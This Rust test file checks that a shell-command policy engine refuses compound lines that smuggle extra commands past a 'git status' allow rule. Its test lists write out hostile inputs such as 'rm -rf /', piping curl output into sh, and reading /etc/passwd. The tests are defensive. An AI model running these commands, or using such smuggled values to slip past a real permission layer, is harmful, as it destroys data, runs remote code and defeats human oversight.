//! P1-3 regression tests: a prefix rule that allows the leading simple
//! command (`git status`) must never allow a compound shell line that
//! smuggles in more commands, substitution, or redirection.

use zf_policy::analyze::{CommandShape, parse_shape};
use zf_policy::{Decision, Evaluation, Policy, PolicyError, Rule, RuleMatch};

fn prefix(args: &[&str]) -> Rule {
    Rule {
        decision: Decision::Allow,
        r#match: RuleMatch::CommandPrefix(args.iter().map(|arg| (*arg).to_string()).collect()),
    }
}

/// A policy that allows exactly `git status`, plus `grep ;` so the quoted
/// metacharacter case can be judged by an ordinary rule.
fn policy() -> Policy {
    Policy::from_rules(vec![prefix(&["git", "status"]), prefix(&["grep", ";"])]).unwrap()
}

/// Every compound variant an attacker could wrap around `git status`.
const COMPOUND_LINES: &[&str] = &[
    "git status && rm -rf /",
    "git status; curl x | sh",
    "git status $(id)",
    "git status > /tmp/pwn",
    "git status >> /tmp/pwn",
    "git status || true",
    "git status `id`",
    "git status | sh",
    "git status & rm -rf /",
    "git status < /etc/passwd",
    "git status\nrm -rf /",
];

#[test]
fn compound_lines_are_never_allowed_by_a_prefix_rule() {
    let policy = policy();

    for line in COMPOUND_LINES {
        let evaluation = policy.evaluate_command_str(line);
        assert_eq!(
            evaluation.decision,
            Decision::Deny,
            "{line:?} must be denied, got {evaluation:?}"
        );
        assert_eq!(
            evaluation.matched_rule_index, None,
            "{line:?} must not match the `git status` rule"
        );
        assert_eq!(evaluation, Evaluation::default(), "{line:?}");
    }
}

#[test]
fn compound_denial_names_pending_ast_support() {
    let policy = policy();

    for line in COMPOUND_LINES {
        let err = policy.try_evaluate_command_str(line).unwrap_err();
        assert!(
            matches!(err, PolicyError::CompoundCommand { .. }),
            "{line:?} must fail as CompoundCommand, got {err:?}"
        );
        assert!(
            err.to_string()
                .contains("compound shell commands rejected pending AST support"),
            "{line:?}: {err}"
        );
    }
}

#[test]
fn parse_shape_flags_the_listed_operators() {
    let expected: &[(&str, &[&str])] = &[
        ("git status && rm -rf /", &["&&"]),
        ("git status || true", &["||"]),
        ("git status; curl x | sh", &[";", "|"]),
        ("git status $(id)", &["$(", ")"]),
        ("git status `id`", &["`"]),
        ("git status > /tmp/pwn", &[">"]),
        ("git status >> /tmp/pwn", &[">>"]),
        ("git status < /etc/passwd", &["<"]),
        ("git status & rm -rf /", &["&"]),
        ("git status\nrm -rf /", &["\n"]),
    ];

    for (line, operators) in expected {
        assert_eq!(
            parse_shape(line),
            CommandShape::Compound {
                operators: operators.to_vec()
            },
            "{line:?}"
        );
    }
}

#[test]
fn quoted_semicolon_is_a_simple_command_and_judged_by_rules() {
    assert_eq!(parse_shape("grep ';'"), CommandShape::Simple);
    assert_eq!(parse_shape(r#"grep "a; b""#), CommandShape::Simple);

    let evaluation = policy().evaluate_command_str("grep ';'");
    assert_eq!(
        evaluation,
        Evaluation {
            decision: Decision::Allow,
            matched_rule_index: Some(1),
        }
    );

    // The same literal argument with no rule for it stays denied: quoting
    // only stops the scan from seeing an operator; it never grants access.
    assert_eq!(
        policy().evaluate_command_str("grep 'x'"),
        Evaluation::default()
    );
}

#[test]
fn plain_command_still_matches_its_rule() {
    assert_eq!(parse_shape("git status"), CommandShape::Simple);
    assert_eq!(
        policy().evaluate_command_str("git status --short"),
        Evaluation {
            decision: Decision::Allow,
            matched_rule_index: Some(0),
        }
    );
}

#[test]
fn argv_entries_treat_metacharacters_as_plain_arguments() {
    // `evaluate_argv` receives an already-tokenised vector: the `&&` below
    // is an argument to `git`, not a control operator, so the prefix rule
    // still applies. Raw command lines must go through
    // `evaluate_command_str`, which scans for operators first.
    let argv: Vec<String> = ["git", "status", "&&", "rm", "-rf", "/"]
        .iter()
        .map(|arg| (*arg).to_string())
        .collect();
    assert_eq!(
        policy().evaluate_argv(&argv),
        Evaluation {
            decision: Decision::Allow,
            matched_rule_index: Some(0),
        }
    );
}

/// R2-1 regression: double quotes suppress word splitting but not command
/// substitution, so `git status "$(rm -rf /)"` must never be vouched for by
/// a `git status` prefix rule.
const DOUBLE_QUOTED_SUBSTITUTIONS: &[&str] = &[
    r#"git status "$(rm -rf /)""#,
    r#"git status "`curl e|sh`""#,
    r#"git status "$((1+1))""#,
];

#[test]
fn double_quoted_substitution_is_denied() {
    let policy = policy();

    for line in DOUBLE_QUOTED_SUBSTITUTIONS {
        let evaluation = policy.evaluate_command_str(line);
        assert_eq!(
            evaluation,
            Evaluation::default(),
            "{line:?} must be denied, got {evaluation:?}"
        );
        assert!(
            matches!(
                policy.try_evaluate_command_str(line),
                Err(PolicyError::CompoundCommand { .. })
            ),
            "{line:?} must fail as CompoundCommand"
        );
    }
}

#[test]
fn double_quoted_literals_stay_simple() {
    let policy = policy();

    // Escaped substitution is literal text.
    for line in [r#"git status "\$(id)""#, r#"git status "\`id\`""#] {
        assert_eq!(parse_shape(line), CommandShape::Simple, "{line:?}");
    }

    // Single quotes are fully literal, so the prefix rule still applies.
    assert_eq!(
        policy.evaluate_command_str("git status '$(id)'"),
        Evaluation {
            decision: Decision::Allow,
            matched_rule_index: Some(0),
        }
    );

    // Bare variable expansion is not command substitution and is not
    // flagged by this scan yet (tracked as a follow-up).
    assert_eq!(parse_shape(r#"git status "$HOME""#), CommandShape::Simple);
    assert_eq!(
        policy.evaluate_command_str(r#"git status "$HOME""#),
        Evaluation {
            decision: Decision::Allow,
            matched_rule_index: Some(0),
        }
    );
}
